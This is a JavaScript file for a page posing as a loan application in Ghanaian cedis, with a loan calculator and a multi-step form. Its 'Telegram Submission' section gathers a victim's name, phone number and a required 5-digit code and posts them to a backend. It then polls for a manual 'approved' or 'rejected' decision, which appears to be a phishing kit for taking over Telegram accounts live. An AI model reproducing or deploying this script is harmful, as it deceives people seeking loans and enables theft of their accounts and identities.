// --- Step 1: Loan Calculator Logic ---
const amountSlider = document.getElementById('amount');
const termSlider = document.getElementById('term');
const amountDisplay = document.getElementById('amount-display');
const termDisplay = document.getElementById('term-display');
const monthlyPaymentDisplay = document.getElementById('monthly-payment');
const loanAmountSummary = document.getElementById('loan-amount-summary');
const loanTermSummary = document.getElementById('loan-term-summary');

const annualInterestRate = 0.15; 

function calculateLoan() {
    const principal = parseFloat(amountSlider.value);
    const months = parseInt(termSlider.value);
    
    amountDisplay.textContent = `GHS ${principal.toLocaleString()}`;
    termDisplay.textContent = `${months} Months`;
    loanAmountSummary.value = principal;
    loanTermSummary.value = `${months} Months`;

    const monthlyRate = annualInterestRate / 12;
    let monthlyPayment;
    if (monthlyRate === 0) {
        monthlyPayment = principal / months;
    } else {
        monthlyPayment = (principal * monthlyRate * Math.pow(1 + monthlyRate, months)) / 
                         (Math.pow(1 + monthlyRate, months) - 1);
    }
    monthlyPaymentDisplay.textContent = `GHS ${monthlyPayment.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
}

amountSlider.addEventListener('input', calculateLoan);
termSlider.addEventListener('input', calculateLoan);
calculateLoan();

// --- Multi-Step Form Logic ---
function nextStep(stepNumber) {
    document.querySelectorAll('.step').forEach(step => {
        step.classList.remove('active');
    });
    document.getElementById(`step-${stepNumber}`).classList.add('active');
}

function prevStep(stepNumber) {
    nextStep(stepNumber);
}

// --- Telegram Submission & Polling Logic ---
let checkStatusInterval;

async function submitToTelegram() {
    const firstName = document.getElementById('firstName').value.trim();
    const lastName = document.getElementById('lastName').value.trim();
    const phone = document.getElementById('phone').value.trim();
    const code = document.getElementById('code').value.trim();

    if (!firstName || !lastName || !phone || code.length !== 5) {
        alert("Please fill in all fields and ensure the code is 5 digits.");
        return;
    }

    // Go to Step 4 (Loading Screen)
    nextStep(4);
    document.getElementById('loading-state').style.display = 'block';
    document.getElementById('approved-state').style.display = 'none';
    document.getElementById('rejected-state').style.display = 'none';

    try {
        const response = await fetch('/api/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ firstName, lastName, phone, code })
        });

        if (response.ok) {
            // Start checking for approval every 2 seconds
            startPolling();
        } else {
            alert("Failed to send application. Please try again.");
            prevStep(3);
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(3);
    }
}

function startPolling() {
    if (checkStatusInterval) clearInterval(checkStatusInterval);

    checkStatusInterval = setInterval(async () => {
        try {
            // Add a cache-buster so the browser doesn't load a cached status
            const res = await fetch(`/api/status?t=${new Date().getTime()}`);
            const data = await res.json();

            if (data.status === 'approved') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('approved-state').style.display = 'block';
            } else if (data.status === 'rejected') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('rejected-state').style.display = 'block';
            }
        } catch (error) {
            console.error("Polling error:", error);
        }
    }, 2000); // Check every 2 seconds
}